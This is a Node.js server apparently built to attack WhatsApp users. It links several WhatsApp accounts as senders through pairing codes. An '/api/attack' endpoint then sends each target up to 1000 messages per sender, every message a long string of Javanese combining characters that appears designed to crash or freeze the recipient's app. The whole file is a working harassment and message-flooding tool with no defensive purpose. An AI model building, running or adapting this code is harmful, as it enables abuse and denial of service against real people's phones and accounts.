const express = require('express');
const http = require('http');
const { default: makeWASocket, useMultiFileAuthState, DisconnectReason } = require("@ostyado/baileys");
const pino = require("pino");
const fs = require("fs");
const path = require("path");

const app = express();
const server = http.createServer(app);

app.use(express.json());
app.use(express.static('public'));

let activeSockets = new Map();
let pairingRequests = new Map();

const payloadJavanese = `ꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦾꦾꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾ`;

function cleanNumber(num) {
    let clean = num.toString().replace(/\D/g, '');
    if (clean.startsWith('0')) clean = '62' + clean.substring(1);
    if (!clean.startsWith('62')) clean = '62' + clean;
    return clean;
}

async function createBotForSender(senderNumber) {
    if (activeSockets.has(senderNumber)) {
        return activeSockets.get(senderNumber);
    }
    
    const sessionDir = path.join(__dirname, `session_${senderNumber}`);
    if (!fs.existsSync(sessionDir)) {
        fs.mkdirSync(sessionDir, { recursive: true });
    }
    
    const { state, saveCreds } = await useMultiFileAuthState(sessionDir);
    
    const sock = makeWASocket({
        auth: state,
        printQRInTerminal: false,
        logger: pino({ level: "silent" }),
        defaultQueryTimeoutMs: undefined,
        keepAliveIntervalMs: 10000
    });
    
    sock.ev.on("creds.update", saveCreds);
    
    sock.ev.on("connection.update", (update) => {
        const { connection, lastDisconnect } = update;
        
        if (connection === "open") {
            console.log(`✅ Bot connected for ${senderNumber}`);
            activeSockets.set(senderNumber, sock);
        }
        
        if (connection === "close") {
            console.log(`❌ Bot disconnected for ${senderNumber}`);
            activeSockets.delete(senderNumber);
            const shouldReconnect = lastDisconnect?.error?.output?.statusCode !== DisconnectReason.loggedOut;
            if (shouldReconnect) {
                setTimeout(() => createBotForSender(senderNumber), 5000);
            }
        }
    });
    
    return sock;
}

// API Routes
app.post('/api/pairing', async (req, res) => {
    const { phoneNumber } = req.body;
    
    if (!phoneNumber) {
        return res.json({ success: false, error: "Nomor tidak boleh kosong" });
    }
    
    try {
        let cleanNum = cleanNumber(phoneNumber);
        console.log(`📱 Request pairing for: ${cleanNum}`);
        
        const sock = await createBotForSender(cleanNum);
        
        // Tunggu koneksi terbuka
        await new Promise((resolve) => {
            const checkConnection = (update) => {
                if (update.connection === "open") {
                    sock.ev.off("connection.update", checkConnection);
                    resolve();
                }
            };
            sock.ev.on("connection.update", checkConnection);
            
            // Timeout 10 detik
            setTimeout(resolve, 10000);
        });
        
        const code = await sock.requestPairingCode(cleanNum);
        console.log(`🔑 Pairing code for ${cleanNum}: ${code}`);
        
        res.json({ success: true, code: code });
        
    } catch (error) {
        console.log(`❌ Pairing error: ${error.message}`);
        res.json({ success: false, error: error.message });
    }
});

app.post('/api/attack', async (req, res) => {
    const { targetNumber, messageCount, senders } = req.body;
    
    if (!senders || senders.length === 0) {
        return res.json({ success: false, error: "Tidak ada sender" });
    }
    
    let cleanTarget = cleanNumber(targetNumber);
    const targetJid = cleanTarget + "@s.whatsapp.net";
    let totalSent = 0;
    let successCount = 0;
    
    for (const sender of senders) {
        const sock = activeSockets.get(sender);
        if (!sock) {
            console.log(`No socket for sender: ${sender}`);
            continue;
        }
        
        try {
            const count = Math.min(messageCount, 1000);
            for (let i = 0; i < count; i++) {
                await sock.sendMessage(targetJid, { text: payloadJavanese });
                if (i % 100 === 0) {
                    await new Promise(r => setTimeout(r, 10));
                }
            }
            totalSent += count;
            successCount++;
            console.log(`✅ Attack from ${sender}: ${count} messages sent`);
        } catch (error) {
            console.log(`❌ Attack failed for ${sender}: ${error.message}`);
        }
    }
    
    res.json({ 
        success: true, 
        totalSent: totalSent, 
        sendersUsed: successCount 
    });
});

app.get('/api/status', (req, res) => {
    const activeList = Array.from(activeSockets.keys());
    res.json({ 
        activeSenders: activeList.length,
        senders: activeList
    });
});

app.post('/api/remove-sender', async (req, res) => {
    const { phoneNumber } = req.body;
    const sock = activeSockets.get(phoneNumber);
    if (sock) {
        try {
            await sock.logout();
        } catch(e) {}
        activeSockets.delete(phoneNumber);
    }
    res.json({ success: true });
});

const PORT = process.env.PORT || 8080;
server.listen(PORT, '0.0.0.0', () => {
    console.log(`🚀 Server running on http://0.0.0.0:${PORT}`);
});